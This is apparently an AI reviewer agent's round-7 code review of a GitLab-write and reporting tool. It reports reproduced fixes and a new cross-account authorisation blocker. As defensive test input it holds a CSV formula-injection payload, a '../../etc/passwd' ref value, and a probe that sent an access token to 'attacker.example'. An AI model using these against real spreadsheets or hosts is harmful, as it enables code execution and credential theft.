# UniOrchestra — code review round 7 of `8a0481c..6a42b99`

`TC-023R7` · [CR] · 2026-12-10 · target `C:\Users\Admin\work\uniorchestra` @ `6a42b99`, read-only
Round 1: `2026-12-10-code-review.md` · 2: `…-r2.md` · 3: `…-r3.md` · 4: `…-r4.md` (1 BLOCKER)
Round 5: `…-r5.md` (**APPROVED `4c68e5b`**) · 6: `…-r6.md` (3 BLOCKER / 6 MAJOR / 11 NIT @ `8a0481c`)
Normative sources: `01-spec/uniorchestra-spec.en.md`, `01-spec/acceptance-matrix.md`,
`00-brief/gap-register.md`, `00-brief/decisions-2026-12-10.md`

## Verdict

**CHANGES REQUIRED — 1 BLOCKER / 0 MAJOR in the card (all four closed) / 5 NIT / 2 carried majors
still open.**

**`6a42b99312453d87113bee2de1c575d522e5acd7`** is not the sha I can hand to QA yet, but it is much
closer than `8a0481c`:

1. All three r6 blockers are fixed and I reproduced each fix on the **same registry** that produced
   the r6 failure, including a pre-fix checkout at `8a0481c` for the contrast (§3).
2. All four majors the card names are fixed, each with a test that fails on the old code (§4).
3. The one new blocker is **B6-1's own class left open on a second axis**: `_project` is now strict
   by `gitlab_id`, but `gitlab_id` is not unique in the schema — the unique key is
   `(account_id, gitlab_id)`. Two linked accounts (a host switch through `/settings/gitlab` creates
   the second) with a colliding numeric id resolve to the oldest row, so the **opt-in and active
   checks are applied to one host's project while the request goes to the configured host's project
   with that id**. Reproduced in both directions (§3 B7-1). The card's exact scenario — registry-id
   vs GitLab-id on one host — passes.

Line numbers are at `6a42b99`.

---

## 1. Scope and evidence

| Item | Value |
|---|---|
| Range reviewed | `8a0481c..6a42b99` — 10 files, +721 / −140 |
| Product code | `gitlab_write.py` (+192/−…), `reporting.py` (+115), `__main__.py` (+39), `jobs/hello_world.py` (+23), `jobs/__init__.py` (+4) |
| Tests | `test_gitlab_write.py` (+131), `test_report_and_export.py` (+173), `test_tc021_hello_world.py` (+71) |
| Docs | `docs/dev-notes-TC-023F.md` (new, 97 lines), `scripts/repro_tc020.py` (updated call sites) |
| Suite run by [CR] | `PYTHONPATH=. ./.venv/Scripts/python.exe -m pytest tests/ -q` → **450 passed, 1 skipped, 1 warning, 41.79 s**, exit 0 |
| Skip | `tests/test_report_and_export.py:341` — `symlinks are not available on this platform` (§6) |
| My probes | 8 scripts written for this round (parts A–I), all under `…\hermes\cache\scratch\cr_r7\`; every transcript in §3–§5 is my own run |
| Dev note | read **after** every reproduction, to compare claims — not as a source |
| Working tree | clean at `6a42b99`; I wrote nothing into the product clone (one pre-fix worktree added and removed) |
| Secret scan of the diff | none — no `glpat-`/token literal in the added lines; `repro_tc020.py` still only asserts the fixture token's absence |
| Repro script | `scripts/repro_tc020.py` runs green on this sha (§3, B6-1 sub-note) |

Every scenario runs against `httpx.MockTransport`; nothing here touched `haryatimoktar/hello-world`.
I did not re-run TC-021F's live proof (unchanged limitation from r6).

---

## 2. The card's five questions, answered

| # | Question | Answer |
|---|---|---|
| 1 | B6-1 wrong-project resolution on one host | **Fixed and proven.** Registry `1/gitlab 3 active`, `3/gitlab 50 inactive`: `ensure_branch(3)` → `POST /api/v4/projects/3/repository/branches`; the pre-fix code refused with row 3's `inactive` guard. Passing a registry id is a hard 404 with zero HTTP calls. **But** the id is still ambiguous across accounts → **B7-1, BLOCKER**. |
| 1b | Are the parameter names unambiguous? | **Yes.** Writer methods take `gitlab_project_id`; the opt-in helpers take `registry_id`; signatures below prove it. `_send`/`_existing_file`/`_write_file` still take `api_id`/`project_id`-free paths (§5 N7-1 on `opted_in`). |
| 2 | B6-3 `--out` guards | **Fixed and proven, all three cases, DB byte-identical (sha256) after every refusal** — including the exact r6 command line with no `--db`, a hard link to the DB, and `report monthly`. Details §3. |
| 3 | B6-2 CSV neutralisation + the Leader's `" {=x"` observation | **Fixed.** All four leads and leading tab/space-then-lead are neutralised; JSONL untouched. The `" {=x"` case is **not a defect — NIT at most**: `{` and NBSP are not formula leads, and the card's "after a leading tab/space" is implemented. Severity does not change with latent-vs-live: §3. |
| 4 | The four majors | **All four closed**, each proven (§4). M6-1 budget per run, M6-2 project `default_branch` protected, M6-3 per-job decision filtering, M6-4 collision-free branch suffix. |
| 5 | The skipped symlink test | A real platform gap, not a code defect. What it leaves open and the QA consequence: §6. **QA must record it as a CONDITION** unless it is executed on a host that can create symlinks, or the Leader rules the hard-link evidence sufficient. |

---

## 3. The r6 blockers, re-tested — and the one new blocker

### B6-1 — CLOSED on one host, proven against the pre-fix code

`gitlab_write.py:171-193` (`_project`), reached from `ensure_branch:230`, `put_file:286`,
`read_file:331`, `find_mr:348`, `open_mr:447`.

Same registry the r6 report used (`id 1 ↔ gitlab 3` active, `id 3 ↔ gitlab 50` inactive, both opted
in so the guard under test is `active`), plus a filler row so registry id 3 exists:

```
[A1] registry: {'acme/alpha': (1, 3, 1), 'acme/filler': (2, 7, 1), 'acme/inactive': (3, 50, 1)}
[A1] ensure_branch(3) -> created=True
[A1] HTTP paths: ['/api/v4/projects/3/repository/branches']
[A1] PASS
[A1b] gitlab_id 50 (row 3, inactive) -> refused status=403: project acme/inactive is inactive; writes refused
[A1b] http calls: 0
[A2] registry id 1 -> refused status=404 http_calls=0: project with GitLab id 1 is not registered
[A2] registry id 2 -> refused status=404 http_calls=0: project with GitLab id 2 is not registered
```

The same scenario against a worktree at `8a0481c` (the code the card calls defective):

```
[I0] imported gitlab_write from: …\cr_r7\base-8a0481c\uniorchestra\gitlab_write.py
[I0] _project source has fallback: True
[I0] registry: {'acme/alpha': (1, 3), 'acme/filler': (2, 7), 'acme/inactive': (3, 50)}
[I1] PRE-FIX ensure_branch(3) refused status=403: project acme/inactive is inactive; writes refused | http calls=0
```

That is the defect the card named, and it is gone: the new resolver never consults `id`.

Parameter names, from `inspect.signature` at `6a42b99`:

```
GitLabWriter.ensure_branch(self, gitlab_project_id, branch, ref='main')
GitLabWriter.put_file(self, gitlab_project_id, path, branch, content, message)
GitLabWriter.read_file(self, gitlab_project_id, path, branch)
GitLabWriter.find_mr(self, gitlab_project_id, source, target=None, state='opened')
GitLabWriter.open_mr(self, gitlab_project_id, source, target, title, description, labels=None)
GitLabWriter.opted_in(self, gitlab_project_id)              # see N7-1
project_optin(conn, registry_id) / is_write_enabled(conn, registry_id)
set_write_optin(conn, registry_id, enabled, ...) / enable_… / revoke_… / _lookup_project(conn, registry_id)
```

Both id spaces are now named. `grep -rn "\.ensure_branch(\|\.put_file(\|…" uniorchestra/ scripts/`
shows every caller passing `gitlab_id` (`hello_world.py:537,566,574,585,618,623`,
`repro_tc020.py:122-163`), and `scripts/repro_tc020.py` runs green.

### B7-1 — BLOCKER — `gitlab_id` alone is not a key, so two linked accounts re-open B6-1

`uniorchestra/gitlab_write.py:173-175` — wrong — `SELECT * FROM projects WHERE gitlab_id = ?`
with `fetchone()`; the schema's only uniqueness is `UNIQUE (account_id, gitlab_id)`
(`uniorchestra/db.py:40-49`), and `accounts.host` is what separates the id spaces
(`db.py:36-44`). A table scan returns the **oldest** row that carries that number, which may belong
to a different host than the client the writer was built with.

Why it matters — two directions, one registry (two accounts, both hosts' projects numbered from the
same low ids, which is what a second self-hosted instance looks like):

```
[H0] row 1: host=https://gitlab.example  gitlab_id=42 path=acme/old-opted     active=1   (opted in)
[H0] row 2: host=https://gitlab.example  gitlab_id=43 path=acme/old-unopted   active=1   (not opted in)
[H0] row 3: host=https://gitlab.other    gitlab_id=42 path=beta/new-unopted   active=1   (NOT opted in)
[H0] row 4: host=https://gitlab.other    gitlab_id=43 path=beta/new-opted     active=1   (opted in)
[H1] ensure_branch(42) on https://gitlab.other AUTHORISED by the old host's opt-in -> True
     | calls: ['/api/v4/projects/42/repository/branches']
[H2] put_file(43) refused status=403: project acme/old-unopted is not opted in for writes
     (the project that IS opted in on https://gitlab.other)
```

`[H1]` is the opt-in door read from a **different project**: `beta/new-unopted` has no opt-in row on
its own account, yet a branch is created on it because `acme/old-opted` (same number, other host) is
opted in. `[H2]` is the mirror image: a project that *is* opted in is refused with a message naming
the other host's project.

Reachable through the product's own UI, not a hand-built registry:
`app.py:220-243` — `POST /settings/gitlab` takes a `host` form field and calls
`projects.link_account(host=host, …)`, so saving the form with a different host adds a second
account; `projects.list_projects` (`projects.py:168-173`) joins `accounts` with no host filter, so
both hosts' rows sit in one list and the opt-in toggles key on the registry row. `GET /` renders
`a.host` in the account block (`templates/index.html:15`) — two hosts is a state the UI shows.

Why this is the same class the card asked to close: `docs/dev-notes-TC-023F.md:9-11` states the
contract as "resolve only `WHERE gitlab_id = ?`. There is no registry-row fallback." A resolver keyed
on a non-unique column is not strict; it is fallback-free and still ambiguous. The r6 fix removed
one ambiguity (id vs GitLab id) and left the other (which account's GitLab id).

**Exact fix — make the ambiguity a refusal, not a guess** (three lines, cannot misfire):

```python
# gitlab_write.py:173
rows = self.conn.execute(
    "SELECT * FROM projects WHERE gitlab_id = ?", (int(gitlab_project_id),)
).fetchall()
if len(rows) > 1:
    raise GitLabWriteError(
        409,
        f"project id {gitlab_project_id} is ambiguous: {len(rows)} linked accounts carry it; "
        "writes need one host per registry (accounts: "
        + ", ".join(str(r["account_id"]) for r in rows) + ")",
    )
row = rows[0]   # or rows[0] only when len(rows) == 1
```

Preferred if two hosts are meant to coexist: resolve `(account_id, gitlab_id)` where the account is
the one whose `host == self.client.host.rstrip("/")` (`GitLabClient.host`, `gitlab.py:69`), and raise
404 when no row matches that pair. Either way add one test linking two accounts with the same
`gitlab_id` — one row opted in, the other not — asserting the write is refused (or the correct host's
row is used), because no current test links two hosts (`grep -rn "link_account" tests/` → one `HOST`
everywhere).

Severity note for the Leader: this is **not a regression** — the old fallback had the same blind
spot — and it cannot fire on a registry that has only ever held one account, which is this node's
state today. I am blocking on it because the consequence is an authorisation decision taken from a
different object, and because a three-line refusal closes it. If you rule the single-account registry
the supported contract instead, the equivalent is a `UNIQUE (gitlab_id)` index plus a documented
migration path for a host switch, and a one-line downgrade of this finding.

### B6-2 — CLOSED — and the `" {=x"` observation judged

`reporting.py:42-53` (`csv_cell`), applied at `:281` (`writer.writerow`).

Card's four leads, plus leading whitespace, plus the Leader's value, measured directly and through
the exported CSV:

```
=cmd|' /C calc'!A0   -> '=cmd|' /C calc'!A0
+1+1                 -> '+1+1
-1+1                 -> '-1+1
@SUM(1+1)            -> '@SUM(1+1)
"\t=x"               -> "'\t=x"
" =x"                -> "' =x"
"  =x"               -> "'  =x"
" {=x"               -> " {=x"          <- unchanged (first non-space char is "{")
"\xa0=x"             -> "\xa0=x"        <- unchanged (NBSP is not stripped)

[C3] rows: 10
[C3] formula-leading cells after export: []
[C4] jsonl correlations: unchanged for all ten values; jsonl inputs round-trip: True
```

**Judgement: NIT, and arguably not a finding at all.** The card said "after a leading tab/space",
and `csv_cell:50` does exactly that: `value.lstrip("\t ")`. The literal string in the Leader's note,
`" {=x"`, is space + `{` — `{` is not a formula lead in Excel, LibreOffice or Sheets, so the cell
cannot execute whether it is prefixed or not; the same is true of the NBSP variant. The requirement
is met; what the observation catches is a hypothetical superset ("neutralise any leading
whitespace"), not a live bypass.

**Latent vs live.** `inputs` is JSON and begins `{` for every row (confirmed: all ten exported rows
start `{"v":`), so the `inputs` column can never carry a formula lead; the live vector stays the
free-text columns `correlation_id`, `stage`, `reason_code` — and those are now neutralised. So the
"latent" note *reduces* the residual risk further; it does not make the untested `" {=x"` case
matter. Nothing requested. If the Leader wants the literal reading anyway, the one-line change is
`probe = value.lstrip()` (a superset that also strips NBSP/newlines and is harmless because the JSONL
path is untouched), but I would not spend a round on it.

### B6-3 — CLOSED — three refusals, DB byte-identical, including the r6 command line

`reporting.py:56-99` (`_same_file`, `_guard_output`), `:213-227` (`_stream_for`), `:157-201`
(`write_monthly_report`), `__main__.py:20-21` (`_db_path`).

Scratch tree, 4-row chained DB, `sha256 5f2273f80b71c8549943a849a97384dfa2a5f5908f4c676099c75745d4e700ae`
before every attempt:

```
[B1] --out data.db (relative)        code=2 db_unchanged=True  refusing --out 'data.db': it is the decision database 'data.db'
[B2] --out <abs db>                  code=2 db_unchanged=True
[B3] --out ./data/../data.db         code=2 db_unchanged=True  (realpath, not string compare)
[B4] --out data.db --format csv      code=2 db_unchanged=True
[B5] --out <outside the tree>        code=2 db_unchanged=True  outside the working tree '…\wt'; pass --force-path to override
[B6] --out missing/decisions.csv     code=2 db_unchanged=True  parent directory 'missing' does not exist; pass --mkdir
[B7] report monthly --out data.db    code=2 db_unchanged=True  (window 2024-12, non-empty)
[B8] report monthly --out <outside>  code=2 db_unchanged=True
[B9] hard link -> the DB            code=2 db_unchanged=True  it is the decision database 'data.db'
[B9] report via the hard link        code=2 db_unchanged=True
[B12] verify_chain: [] | rows: 4 | sha256 unchanged True
[F]  no --db, --out data/uniorchestra.db (the r6 command line) code=2 db_unchanged=True
[F]  no --db, --out <abs default db>                          code=2 db_unchanged=True
[B11] --mkdir / --force-path accept the same inputs when asked: code=0, file written
```

`B9` matters because it is the same `os.path.samefile` branch the skipped symlink test would
exercise (§6). The `report monthly` path refuses **after** the empty-window early return, which is
correct: an empty window writes nothing, so there is nothing to guard.

---

## 4. MAJORS — the four the card names, all closed

### M6-1 — CLOSED — the budget is a run-owned object, and eight jobs in one process all pass

`gitlab_write.py:60-90` (`WriteBudget`, `WriteBudgetExceeded`), `:120-121` (injected or fresh),
`__main__.py:104-106` (one budget per invocation).

```
[D1] shared budget used after two writers: 2
[D1] third write refused WriteBudgetExceeded status=429: write budget exhausted: MAX_WRITES_PER_RUN=3; refusing ensure_branch
[D1] fresh writer budget used: 1 own object: True
[D1] module global _write_count gone: True
[E1] eight local jobs in one process: exit codes [0, 0, 0, 0, 0, 0, 0, 0]
[E1] branches created: 8 MRs: 8
[E1] any 429/refused row: none
[E2] same job re-run exit=0 rows_before=12 rows_after=12 dup=0
[E3] refused job run twice: correlation rows [1, 1]  (no duplicate on the retry)
```

The r6 reproduction (job 7 refused with `GIT/refused status=429`) no longer reproduces. The unit is
now the writer (one per job, one per CLI run). Residual, stated not fixed: one writer shared across
many jobs still caps at 20 with no `reset()` call — no production path does that today
(`agent.py`'s `executor_factories` is still unwired; `grep -rn executor_factories uniorchestra/` →
`agent.py` only), so it is a note for whoever wires the dispatcher, not a defect. The refusal message
still says `MAX_WRITES_PER_RUN=` for an injected cap → N7-5.

### M6-2 — CLOSED — the project's own default branch is protected

`gitlab_write.py:195-211` (`_branch(..., project=)`), called with the resolved row from
`ensure_branch:231`, `put_file:287`, `find_mr:349-353`, `open_mr:448-451`.

Project `acme/trunk` with `default_branch=develop`:

```
[D2] put_file -> develop:      refused status=400 http_calls=0: refusing to write to protected branch 'develop'
[D2] ensure_branch -> develop: refused status=400 http_calls=0
[D2] put_file -> main:         refused status=400 http_calls=0   (literal set kept)
[D2] put_file -> feature/x:    allowed (created) http_calls=2
[D2] open_mr target=develop:   1                                  (target still allowed)
```

r6's M6-2 scenario (a direct commit to `develop`) no longer reproduces.

### M6-3 — CLOSED — a second job under one correlation keeps its decisions

`__main__.py:113-118` filters on `row["inputs"].get("job_id") == job_id` among `GIT` rows.

```
[D3] job-111111111111 exit=0  branch uniorchestra/job-111111111111-278b1387217c
[D3] job-111111111112 exit=0  branch uniorchestra/job-111111111112-74d602df7fa5
[D3] rows per job under corr-shared: {None: 18, 'job-111111111111': 3, 'job-111111111112': 3}
[D3] GIT rows per job: {'job-111111111111': 3, 'job-111111111112': 3}
[D3] branches: [both] MRs: [1, 2]
```

r6's `[R5]` (second job's 12 rows dropped) no longer reproduces; both jobs' rows are on disk under
the shared correlation, and the 18 `job_id: None` rows are the non-GIT stages the executor emits
before it knows the branch — they were never part of the dedupe key.

### M6-4 — CLOSED — the branch suffix carries a hash of the full id

`hello_world.py:104-112` (`branch_suffix`, `job_branch`), `:461` (`branch = job_branch(job_id)`).

```
[A6] 'job-abcdefghijkl-one':  short='abcdefghijkl' suffix='abcdefghijkl-d26dc39a029c' len=42
[A6] 'job-abcdefghijkl-two':  short='abcdefghijkl' suffix='abcdefghijkl-975d50ca419a' len=42
[D4] statuses: done done
[D4] created branches: [uniorchestra/job-abcdefghijkl-d26dc39a029c, uniorchestra/job-abcdefghijkl-975d50ca419a]
[D4] MR iids: [1, 2]
[D4] marker files: hello.py on main / on branch A / on branch B   (one marker per branch)
```

Readable prefix kept, 12-hex digest makes collisions structurally impossible short of a SHA-256
prefix collision. r6's one-MR-for-two-jobs scenario no longer reproduces.

---

## 5. NITS

- **N7-1** `gitlab_write.py:485-488` — `opted_in()` no longer answers its own question: it calls
  `_project()` and `return True`, so it is `True` or raises. Measured on a project that has **no**
  opt-in row (and, being the second account's row, is not even the row that answered):
  ```
  [A5] row 5: gitlab_id 42 active 0 opted_in False
  [A5] writer.opted_in(42) returned True (a bool answer for a project with no opt-in row)
  ```
  It has no caller in `uniorchestra/` or `tests/`, but `docs/dev-notes-TC-023F.md:20` documents it as
  a public method. Fix: `return project_optin(self.conn, self._project(gitlab_project_id)["id"]) is not
  None`, or delete it and drop it from the note.
- **N7-2** `gitlab_write.py:227-236` — `ref` is still the one write parameter that never passes
  `_branch` (r6's N6-3), and its default `"main"` is wrong for any project whose default branch is
  not `main`. Measured: `ensure_branch(77, "feature/ref-test", ref="../../etc/passwd")` puts
  `ref=..%2F..%2Fetc%2Fpasswd` on the wire. GitLab will 400 it, so this is a validation/consistency
  nit, not a path traversal. Fix: `ref=None` → `project["default_branch"] or "main"`, then
  `ref = self._branch(ref, label="ref", allow_protected=True, project=project)`.
- **N7-3** `reporting.py:90-98` — an existing directory passed as `--out` reaches `path.open("w")`
  and raises an uncaught `PermissionError` (Windows; `IsADirectoryError` elsewhere): exit 1 with a
  traceback, while every other bad `--out` gets the clean refusal + exit 2
  (`[B10] existing dir as --out code=PermissionError …`, `[F] --out existing directory code=1`).
  Fix: `if target.exists() and target.is_dir(): raise OutputPathError(...)` in `_guard_output`.
- **N7-4** `reporting.py:74-77` — the guard compares only the exact DB path. Measured:
  `--out data.db-journal` is **accepted** and writes 1555 bytes of JSON into a SQLite-owned sidecar
  name; `--out data.db-wal` was written and then absorbed (DB intact, `verify_chain` clean,
  `journal_mode=wal`); `--out data.db-shm` raised `OSError [Errno 22]`. No damage in this run, but the
  sidecar names belong to the database. Fix: refuse `f"{db}{suffix}"` for `-wal`, `-shm`, `-journal`.
- **N7-5** `gitlab_write.py:83-90` — the exhaustion message reports `MAX_WRITES_PER_RUN={self.max_writes}`,
  so an injected `WriteBudget(max_writes=3)` is labelled as the module cap; r6 asked for the message
  to name the run's budget. Fix: `f"write budget for this run exhausted ({self.used} of {self.max_writes})"`.

---

## 6. Platform gap — the skipped symlink test

`tests/test_report_and_export.py:341` skips on this host:

```
SKIPPED [1] tests\test_report_and_export.py:341: symlinks are not available on this platform
```

Cause measured, not assumed: `os.symlink(db, link)` →
`OSError [WinError 1314] A required privilege is not held by the client`. This box has no
`SeCreateSymbolicLinkPrivilege` and Developer Mode is off, so the test skips for every run, **for CI
on this node too** — a green suite here says nothing about the symlink dimension.

What it leaves open, and what I closed by other means:

- The `os.path.samefile` equality branch of `_same_file` (`reporting.py:58-59`) is **proven** by my
  hard-link run (`[B9] samefile=True` → refused, DB sha256 unchanged, both `export` and `report`);
  a hard link exercises the same syscall path a symlink would.
- Still unexecuted on this host: path-level symlink resolution in the containment check
  (`realpath` at `:79-80`) — a link **inside** the tree pointing outside must be refused as
  "outside the working tree", and a link to the DB located outside the tree must be refused as the
  database. Both are safe by construction (samefile is checked first, then `realpath`), but neither
  is executed here, and a future edit could regress them with a green suite.
- `docs/dev-notes-TC-023F.md:54` claims the refusal works "including through a symlink" — a claim
  this host cannot demonstrate. Soften it to "including through a hard link; the symlink case is
  covered by a test that skips on Windows without Developer Mode".

**QA consequence: this is a CONDITION, not a PASS.** The Definition of Done counts a skipped or
unexecuted check as not passed ("any fail, flake, skipped or unexecuted check resets the count"), so
a QA run on this host cannot reach zero-CONDITION while this test skips. Three ways out, all
recorded: (a) run that single test with `pytest tests/test_report_and_export.py::test_out_symlink_to_db_is_refused -q`
on a host/CI image where `os.symlink` works (Linux runner, or Windows with Developer Mode), attach
the output; (b) QA quotes my hard-link evidence (§3 B9) as the executed substitute and records a
CONDITION naming the unexecuted containment case; (c) the Leader rules the CONDITION accepted for
this phase, in `00-brief/`, before QA run 1 — a ruling, not a silent upgrade.

---

## 7. What the tests actually prove now

| Claim | Test | Verdict |
|---|---|---|
| a wrong GitLab id is refused before any request | `test_gitlab_write.py:147-176` | **Proven** — registry id 1 refused 404, `len(mock.calls) == calls_before` |
| passing a GitLab id resolves that project and not the row with that registry id | `test_gitlab_write.py:147-176` (ids 1/2 vs 2/3) | **Proven** — the old code would have sent `/projects/3`; this asserts `/projects/2` |
| **two accounts share one `gitlab_id`** | — | **Absent** (B7-1) |
| the project's own default branch is refused for a write | `test_gitlab_write.py:179-193` | **Proven** — `default_branch=trunk`, zero calls |
| a shared budget is shared and a fresh writer is not | `test_gitlab_write.py:196-224` | **Proven** — `budget.used == 2`, then a fresh writer spends 1 |
| eight jobs in one process | — (my probe) | **Proven by me**, not by the suite |
| CSV: all four leads + leading tab/space | `test_report_and_export.py:251-267` | **Proven** (parametrised, `== "'" + value`) |
| CSV: the export path itself, JSONL unchanged | `test_report_and_export.py:270-313` | **Proven** — reads the file back, `json.loads` round-trip |
| `--out` == the DB leaves it byte-identical | `test_report_and_export.py:316-329` | **Proven** — sha256 before/after |
| `--out` through a symlink | `test_report_and_export.py:332-346` | **Skipped on this host** — §6 |
| `--out` missing parent / outside tree | `test_report_and_export.py:349-398` | **Proven** both, incl. the `--mkdir` / `--force-path` acceptance |
| two jobs under one correlation keep their rows | `test_tc021_hello_world.py:530-584` | **Proven** — `git_job_ids == {first, second}` |
| colliding job-id prefixes never share a branch | `test_tc021_hello_world.py:527-534` | **Proven** (unit level); my `[D4]` proves it end-to-end (2 branches, 2 MRs) |

450 pass, 1 skips, and the one claim the suite cannot make — "the id space is unique" — is B7-1.
That is the substance of "no approval without reading the diff": the rename is complete, the column
it keys on is not unique.

---

## 8. Carried from earlier rounds — status only, not re-reviewed

| Id | Where | Status at `6a42b99` |
|---|---|---|
| M6-5 | `settings_store.py:25,73-77`, `__main__.py:92` | **Open, reproduced.** `operator_name(conn)` → `'operator'` on an empty settings table; `grep -rn operator.name uniorchestra/` returns only the constant at `settings_store.py:25` — still no CLI flag, form field or account fallback. Every local job row is attributed to one constant. |
| M6-6 | `gitlab_write.py:142-148` (`_send`) | **Open, reproduced.** `_send("GET", "https://attacker.example/collect")` reached that URL **with `PRIVATE-TOKEN` attached** (`[D6]`). No path assertion was added; the class still exposes `_send`/`_existing_file`/`_write_file` with no guard of their own. |
| M-N5 | `orca/server.py` `_load_state` | Open, untouched by this range. |
| M-N7 | `db.py:94-140` | Open. |
| M-N8 | `decisions.py:50-51` | Open — `set_write_optin` (`gitlab_write.py:511-560`) still shows the correct `BEGIN IMMEDIATE` pattern; the orca heartbeat path does not. |
| M-N9 | `orca/queue.py` | Open, unchanged. |
| M-N10 | `acceptance-matrix.md`, `gap-register.md` | **Open and larger.** TC-023F adds no matrix row and no AC map (§4 of the dev note is a bullet list, not an AC table); TC-020/021/021F/022 remain ungraded. QA has nothing to grade this round against except the card. |
| M-N11 | `app.py:46-56` | Open — `/settings/gitlab` and `/projects/{id}/write-optin` are CSRF-guarded but still reachable over plain HTTP on a mixed host. |
| N6-3 | `gitlab_write.py:227-236` | Restated as N7-2. |
| N6-11 | `docs/` | Partly addressed: TC-022 still has no dev note; TC-023F's note covers only this fix round. |

Not a code defect, carried from r6 and unchanged: every `docs/dev-notes-TC-0*.md` in this range says
"branch: `main` · no PR", and that is the owner's D7 decision, not a rules breach — recorded here so
the next reader does not re-litigate it.

---

## 9. Limits — what I did not do

- No real GitLab. Every write went through `httpx.MockTransport`; the duplicate-branch and
  duplicate-MR message parsers are exercised against the fixture strings, not a live server.
- No browser run: the two-account reachability claim rests on reading `app.py:220-243` and the
  template, not on clicking the settings form.
- I did not re-run TC-021F's live proof against `haryatimoktar/hello-world`; read-only role, no
  write-scoped token, same as r6.
- The symlink refusal is unexecuted here (§6); the hard link is my substitute, not an equivalent
  for path-level `realpath` behaviour.
- `--out` was not exercised against a path on another volume, a UNC share, or a file the process
  cannot open for other reasons; `[B10]` is the only "cannot be opened" case measured.
- The monthly-report arithmetic comes from `ledger/metrics.monthly_report`, unchanged by this range;
  I checked the wrapper and the guard, not the numbers.

---

## 10. Hand-off

```
[CR] CHANGES REQUIRED - 1 blocker / 0 card-major (4 closed) / 5 nits - sha 6a42b99312453d87113bee2de1c575d522e5acd7
```

**For [Dev]** — one blocking item, three small nits worth batching with it:

1. **B7-1** `gitlab_write.py:173-175`: make the non-unique key a refusal (`len(rows) > 1` → 409) or
   resolve `(account_id, gitlab_id)` from `self.client.host`. Add the two-account test — it is the
   one fixture no test in this repo builds, and it is the fixture that matters. Do not "fix" it by
   ordering the query (`ORDER BY id LIMIT 1` is the r6 defect in a new dress).
2. **N7-1** and **N7-5** are both in `gitlab_write.py`; **N7-3** and **N7-4** are both in
   `_guard_output`. Two files touched, four nits closed.
3. Do not touch M6-5/M6-6 in this fix round: they are unassigned card scope, and mixing them in makes
   the next review untraceable. They need their own card.

**For [QA]** — not ready to grade. After the fix lands on a new sha: (a) re-derive the id space —
  two accounts, colliding `gitlab_id`, one opted in, assert refusal; (b) re-run the CSV matrix and
  read the first character of every cell; (c) hash the DB before/after each `--out` attempt; (d)
  record the symlink skip as a CONDITION with the resolution path you used (§6), because three clean
  runs cannot contain a skip and still be clean.

**For [Leader]** — three items are yours:

- **B7-1's scope**: does this phase support a registry that has ever held two accounts (the settings
  form creates one on a host switch)? If yes, it is a fix before QA. If no, rule the single-account
  registry the contract, say so in `00-brief/`, and I downgrade the finding to a documented
  limitation plus the `UNIQUE (gitlab_id)` index.
- **The symlink CONDITION**: accept it for this phase with my hard-link evidence, or require the one
  test to run on a host that can symlink. Either is a one-line ruling; silence makes QA unable to
  sign off (zero-CONDITION is in the Definition of Done).
- **M6-5 / M6-6** are still open after seven rounds and belong to no card. They are the two
  remaining write-path findings from r6 that touch attribution and the transport choke point; decide
  whether they are Phase 2 scope before the write adapter is used from the persistent dispatcher.

I fixed nothing in this range: B7-1 is a resolver change plus a new fixture, and the nits are [Dev]'s
file edits, not review-time patches.

[CR] CHANGES REQUIRED - 1 blocker / 0 card-major (4 closed) / 5 nits - sha 6a42b99312453d87113bee2de1c575d522e5acd7
